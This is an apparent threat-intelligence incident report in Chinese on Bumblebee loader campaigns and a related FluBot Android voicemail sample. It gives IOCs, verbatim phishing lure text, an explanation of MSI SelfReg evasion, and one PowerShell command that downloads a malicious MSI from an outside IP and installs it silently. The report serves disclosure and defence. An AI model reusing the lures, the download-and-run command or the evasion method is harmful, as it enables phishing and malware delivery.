# [事件] Bumblebee 假语音留言 Voicemail 与 OneDrive 宏文档及 LNK 卷土重来加载链

* **攻击类型**：恶意加载器投递与社会工程诱骗（钓鱼邮件伪装语音留言诱饵 + OneDrive 托管 VBA 宏文档 / LNK 快捷方式触发 PowerShell 与 MSI 静默加载 + 关联移动端 Voicemail 短信钓鱼无障碍诱导样本）
* **活跃时间与地区**：2022 年 3 月首次出现、2023 年 10 月后一度沉寂；2024 年 2 月 8 日在中断四个月后卷土重来，Proofpoint 观测到数千封针对美国企业的钓鱼邮件；2024 年 5 月遭欧洲刑警组织主导的 Operation Endgame 打击后，于 2024 年 10 月再次以新加载链复出 · 主要波及美国及全球企业（关联本地 Android Voicemail 样本首次捕获于 2021-11-26）
* **涉事软件与样本**：
  * **恶意家族**：`Bumblebee` 下载器/加载器（后续常投递 `Cobalt Strike` 信标及 `Akira` 等勒索软件；关联本地实样为 `FluBot-SmsWorm` Android 语音留言变种）
  * **发件人与钓鱼地址**：`info@quarlesaa[.]com`（冒用 `Voicemail Service` / `Eric Quarles & Associates, LLC` 名义，邮件落款地址 `530 Willow Ash Dr, Atlanta, Georgia, 30349`，电话 `+1 (415) 917-4512`）
  * **OneDrive 诱饵链接**：`hxxps[:]//1drv[.]ms/w/s!At-ya4h-odvFe-M3JKvLzB19GQA?e=djPGy`、`hxxps[:]//1drv[.]ms/w/s!AuSuRB5deTxugQ-83_HzIqbBWuE1?e=9f2plW`
  * **伪装载体与载荷文件**：OneDrive 托管 Word 宏文档 `ReleaseEvans#96.docm`（末尾数字变化，文档内伪装消费电子公司 `Humane` / `hu.ma.ne`；SHA-256：`0cef17ba672793d8e32216240706cf46e3a2894d0e558906a1782405a8f4decf`、`86a7da7c7ed5b915080ad5eaa0fdb810f7e91aa3e86034cbab13c59d3c581c0e`）；宏释放临时脚本 `%TEMP%/radD7A21.tmp`（SHA-256：`2bc95ede5c16f9be01d91e0d7b0231d3c75384c37bfd970d57caca1e2bbe730f`）；LNK 压缩包内快捷方式 `Report-41952.lnk`；伪装 `Nvidia` 与 `Midjourney` 安装包的恶意 MSI（`Midjourney.msi` 落地为 `%AppData%\y.msi`）；最终 DLL 载荷 `w_ver.dll`（SHA-256：`c34e5d36bd3a9a6fca92e900ab015aa50bb20d2cd6c0b6e03d070efe09ee689a`）
  * **C2 与载荷托管基础设施**：载荷下载 URL `hxxp[:]//213[.]139.205.131/update_ver`、`hxxp[:]//213[.]139.205.131/w_ver.dat`、`https:///193.242.145.138/mid/w1/Midjourney.msi`；Bumblebee 活跃 C2 域名 `q905hr35[.]life`、C2 IP `49.13.76[.]144:443`（Campaign ID：`dcc3`、`msi`、`lnk001`，RC4 硬编码密钥：`NEW_BLACK`）
  * **关联本地实样（Android Voicemail 同主题诱饵样本）**：`Voicemail52.apk`（应用名 `Voicemail`，本地包内解析包名 `com.snda.wifilocating`，签名证书 `META-INF/APKEASYT.RSA`，SHA-256：`36158735c5442bb6a2f5432226403905551f360d7ce99fa51e9d2b54b7cd02e7`，本地总库路径：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/FluBot-SmsWorm_36158735c544_36158735c5442bb6a2f5432226403905551f360d7ce99fa51e9d2b54b7cd02e7.zip` 及 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/FluBot-SmsWorm_36158735c5442bb6.apk`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：接触与引流（Voicemail 钓鱼邮件 / 压缩包投递）

* **行为序列与强迫交互**：
  1. **2024 年 2 月宏文档波次（Proofpoint 披露）**：攻击者使用发件地址 `info@quarlesaa[.]com` 向美国多家企业发送数千封主题为 `"Voicemail February"` 的钓鱼邮件，声称收件人错过了语音来电，有一条未收听的语音留言，并伪造了一张带播放按钮与文件大小标识（`880 KB`）的 `"Listen to the voice message"` 交互卡片，点击后跳转至托管在微软 `OneDrive`（`1drv[.]ms`）上的恶意 Word 文件。
  2. **2024 年 10 月 LNK + MSI 波次（Netskope 披露）**：在 Operation Endgame 打击行动后，攻击者改用钓鱼邮件诱导目标下载 ZIP 压缩包并解压执行其中的快捷方式文件 `Report-41952.lnk`。
  3. **关联移动端 Voicemail 短信钓鱼波次（本地实样参照）**：在移动端同主题诱饵攻击中，攻击者通过「您有一条新语音留言」短信钓鱼链接诱导用户侧载伪装为 `Voicemail` 的恶意 APK（`Voicemail52.apk`）。
* **真实诱骗原话 / 界面文案**：

> **【Voicemail 钓鱼邮件主题与正文原话（2024 年 2 月波次实景）】**
> * 邮件主题：`"Voicemail February"`（二月语音留言）
> * 发件人：`info@quarlesaa.com`
> * 邮件正文：
>   `"Voicemail Service"`（语音留言服务）
>   `"Good day, You missed a voice call from David on February 7th, 2024, 3:15 PM. You have a single unheard voice message."`（您好，您在 2024 年 2 月 7 日下午 3:15 错过了来自 David 的语音来电。您有一条未收听的语音留言。）
>   `"Listen to the voice message 880 KB"`（收听语音留言 880 KB）
>   `"If you encounter any issues playing the message, kindly contact our customer service. Warm regards, Voicemail Service Staff 530 Willow Ash Dr, Atlanta, Georgia, 30349 Eric Quarles & Associates, LLC +1 (415) 917-4512"`（如果您在播放留言时遇到任何问题，请联系我们的客服。诚挚问候，语音留言服务团队，佐治亚州亚特兰大 Willow Ash Dr 530 号 30349，Eric Quarles & Associates, LLC，+1 (415) 917-4512）

![阶段 1 实景（报告原图）：发件人为 info@quarlesaa.com、主题为 Voicemail February 的语音留言钓鱼邮件，内含模拟播放控件 Listen to the voice message (880 KB) 诱导点击 OneDrive 链接](../../../../assets/report_screenshots/p1_perm/www-proofpoint-com-2122a2fb9f_69dc6272.png)

#### 阶段 2：诱导进入与下载 / 载荷拉取

* **行为序列与强迫交互**：
  1. **OneDrive Word 宏文档路线**：受害者点击邮件中的播放按钮链接后，从 OneDrive 下载名为 `ReleaseEvans#96.docm`（`#` 后数字随机变化）的带宏 Word 文档。文档正文冒用消费电子公司 Humane（`hu.ma.ne`）的企业使命介绍文本掩盖恶意宏，诱导受害者打开文档并点击「启用内容（Enable Content）」以运行 VBA 宏。
  2. **LNK 快捷方式路线**：在 2024 年 10 月波次中，受害者解压 ZIP 后双击 `Report-41952.lnk`（这是整条攻击链中最后一步需要用户交互的操作），立即静默拉起 PowerShell 下载远程伪装成 `Midjourney` 或 `Nvidia` 安装包的恶意 MSI 文件并保存为 `%AppData%\y.msi`。
  3. **关联移动端侧载路线**：在关联 `FluBot-SmsWorm` 样本中，用户点击短信链接侧载安装 `Voicemail52.apk` 并启动应用。
* **真实诱骗原话 / 界面文案**：

> **【恶意 Word 文档内伪装企业声明原文（`ReleaseEvans#96.docm`）】**
> * 文档标题与正文：`"hu.ma.ne — A company where we pride ourselves on being at the forefront of sustainable innovation, social responsibility, and ethical business practices. Our journey began when we were founded by a diverse group of visionaries from various fields: technology, environmental science, and social advocacy."`（hu.ma.ne —— 一家以站在可持续创新、社会责任和道德商业实践前沿为荣的公司。我们的征程始于由来自技术、环境科学与社会倡导等领域的远见者创立之时。）
> * `"Our Mission: Sustainable Innovation / Social Responsibility: At Humane Inc., it's not just about profit... / Ethical Business Practices..."`（我们的使命：可持续创新 / 社会责任：在 Humane Inc. 不仅关乎利润…… / 道德商业实践……）

![阶段 2 实景（报告原图）：恶意 Word 宏文档 ReleaseEvans#96.docm 正文画面，冒用 hu.ma.ne 标志与企业使命文案诱使受害者启用宏](../../../../assets/report_screenshots/p1_perm/www-proofpoint-com-2122a2fb9f_543bc114.png)

#### 阶段 3：端内执行与静默加载 / 移动端高危权限诱导

* **行为序列与强迫交互**：
  1. **VBA 宏两阶段 PowerShell 加载（2024 年 2 月波次）**：Word 文档启用宏后，读取自定义文档属性 `CustomDocumentProperties` 中的 `SpecialProps`、`SpecialProps1`、`SpecialProps2`、`SpecialProps3` 内容，在 Windows 临时目录写入脚本（如 `%TEMP%/radD7A21.tmp`），再通过 `wscript` 执行该临时脚本；脚本中的第一阶段 PowerShell 命令从 `hxxp[:]//213[.]139.205.131/update_ver` 下载第二阶段 PowerShell 脚本，进而从 `hxxp[:]//213[.]139.205.131/w_ver.dat` 下载并在内存中加载 Bumblebee DLL（`w_ver.dll`）。
  2. **MSI `SelfReg` 无额外子进程内存加载（2024 年 10 月波次）**：`Report-41952.lnk` 通过 `msiexec /i %appdata%\y.msi /qn` 静默安装恶意 MSI（`/qn` 参数确保全过程无需任何用户界面交互）。恶意 MSI 不使用常见的 `CustomAction` 拉起 `rundll32.exe` / `regsvr32.exe` / `powershell.exe` 等易被 EDR 监控的子进程，而是利用 MSI 安装包内置的 `SelfReg` 表直接指向 `File` 表中打包在 `disk1` CAB 内的载荷 DLL，由 `msiexec.exe` 进程直接在自身地址空间调用该 DLL 的 `DllRegisterServer` 导出函数，完成 Bumblebee 载荷的内存解包与执行，避免向磁盘写入最终 DLL 并消除异常子进程创建痕迹。
  3. **关联移动端 `Voicemail52.apk` 无障碍诱导（本地实样补充）**：在关联 Android 实样 `Voicemail52.apk` 中，应用启动后立刻在灰色主界面弹出白色 `"Action Required ( 1/2 )"` 对话框，强制要求用户前往系统设置开启 `Voicemail` 的无障碍服务，并提供逐步点击引导；在同序列跨窗催权机制中，恶意软件还会在系统无障碍设置页上方压栈显示通知引导卡（如 `"Update / Attention required"`）并弹窗诱导允许后台持久运行。
* **真实诱骗原话 / 界面文案**：

> **【关联 Android Voicemail 样本 `Voicemail52.apk` 端内强迫交互弹窗原话】**
> * 弹窗标题：`"Action Required ( 1/2 )"`（需要操作 (1/2)）
> * 弹窗正文：`"To install you must turn on the accessibility service for \"Voicemail\". Click \"OK\" to go to the settings and then scroll until you find \"Voicemail\" and click to turn on the accessibility service. If you do not find it click on \"Downloaded / Installed services\" and then click on \"Voicemail\"."`（要完成安装，您必须为 "Voicemail" 开启无障碍服务。点击 "OK" 前往设置，向下滚动找到 "Voicemail" 并点击开启无障碍服务。如果未找到，请点击 "Downloaded / Installed services" 再点击 "Voicemail"。）
> * 按钮文案：`"OK"`（确定）

![阶段 3 实景（本机实拍 · 关联 Android Voicemail 样本 36158735c544）：Voicemail 应用运行后弹出 Action Required (1/2) 对话框，逐步引导用户在系统设置中开启无障碍服务](../../../../assets/samples/android/36158735c544_emu_step1.png)

![阶段 3 实景（本机实拍 · 同序列系统机制参照）：系统无障碍列表页顶部压栈显示 Update / Attention required 引导卡片并叠加后台保活授权弹窗 Let app always run in background?](../../../../assets/samples/android/d079d95e295d_emu_step2.png)

#### 阶段 4：窃密、横移与后续载荷投递

* **行为序列与强迫交互**：
  1. **PC 端 Bumblebee 回连与内网初始访问投递**：Bumblebee 加载器在内存中解密配置（使用明文硬编码 RC4 密钥 `NEW_BLACK`，解密得到 Campaign ID `dcc3` / `msi` / `lnk001` 与端口 `443`），回连 C2 服务器（如 `q905hr35[.]life`、`49.13.76[.]144:443`），作为企业内网初始访问代理（Initial Access Facilitator）投递后续载荷，包括 `Cobalt Strike` 信标与 `Akira` 等勒索软件。
  2. **关联移动端样本通讯录扩散与银行凭据窃取**：关联 `FluBot-SmsWorm` 样本获得无障碍与短信、通知权限后，自动读取联系人列表群发语音留言钓鱼短信实现蠕虫式扩散，并拦截短信验证码与通知内容。

---

### 真实样本静态逆向与代码对抗特征

* **Windows LNK 下载执行命令（Netskope 披露）**：
  ```powershell
  %SystemRoot%\system32\WindowsPowerShell\v1.0\powershell.exe Invoke-WebRequest "https:///193.242.145.138/mid/w1/Midjourney.msi" -OutFile "%appdata%\y.msi";msiexec /i %appdata%\y.msi /qn
  ```
* **MSI 无子进程内存加载机制（`SelfReg` + `File` + `disk1` CAB）**：
  * 规避常规 `CustomAction` 调用 `rundll32.exe`、`regsvr32.exe` 或 `powershell.exe` 的进程树告警特征。
  * 在 MSI 数据库 `SelfReg` 表注册 `File` 表中位于 `disk1` CAB 压缩包内的核心 DLL，使 `msiexec.exe` 在安装阶段直接加载该 DLL 至自身内存空间并调用 `DllRegisterServer` 导出函数解包运行 Bumblebee。
* **Word VBA 宏分片拼接特征（Proofpoint 披露）**：
  * 将脚本内容分散存储在文档 `CustomDocumentProperties` 属性字段（`SpecialProps`、`SpecialProps1`、`SpecialProps2`、`SpecialProps3`），由宏读取拼接写入 `%TEMP%/radD7A21.tmp`，再调用 `wscript` 执行并经两段 PowerShell 拉取 `update_ver` 与 `w_ver.dat`（`w_ver.dll`）。
* **关联本地实样 `Voicemail52.apk` 静态与磁盘实测特征（`36158735c544`）**：
  * **清单权限与组件**：共 16 项权限，显式声明 `BIND_ACCESSIBILITY_SERVICE`、`BIND_NOTIFICATION_LISTENER_SERVICE`、`QUERY_ALL_PACKAGES` 以及短信全套权限 `READ_SMS`、`RECEIVE_SMS`、`SEND_SMS`、`WRITE_SMS`；无障碍辅助逻辑命中 `AccessibilityNodeInfo`。
  * **包结构与签名实测**：APK 共包含 723 个条目，仅含单 `classes.dex`（无原生 `.so` 文件，未发现加壳器特征）；签名证书为 `META-INF/APKEASYT.RSA`（APK Easy Tool 重打包签名）；包内资产仅见 Flutter `InAppWebView` 与 `Appboy` 组件，未发现独立的银行覆盖层 HTML 页面。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Proofpoint: Security Brief — Bumblebee Buzzes Back in Black (2024-02-13)](https://www.proofpoint.com/us/blog/threat-insight/bumblebee-buzzes-back-black)
  * [Netskope Threat Labs: New Bumblebee Loader Infection Chain Signals Resurgence (2024-10-18)](https://www.netskope.com/de/blog/new-bumblebee-loader-infection-chain-signals-possible-resurgence)
* **真实下载样本（关联本地 Android Voicemail 同主题实样）**：
  * **MalwareBazaar**：[SHA-256 `36158735c5442bb6a2f5432226403905551f360d7ce99fa51e9d2b54b7cd02e7`](https://bazaar.abuse.ch/sample/36158735c5442bb6a2f5432226403905551f360d7ce99fa51e9d2b54b7cd02e7/)
  * **本地归档路径**：`样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/raw_archives/FluBot-SmsWorm_36158735c544_36158735c5442bb6a2f5432226403905551f360d7ce99fa51e9d2b54b7cd02e7.zip` 及 `样本总库_All_Samples/01_高危权限诱导_Permission_Inducement/Android/malicious_samples/payloads/FluBot-SmsWorm_36158735c5442bb6.apk`
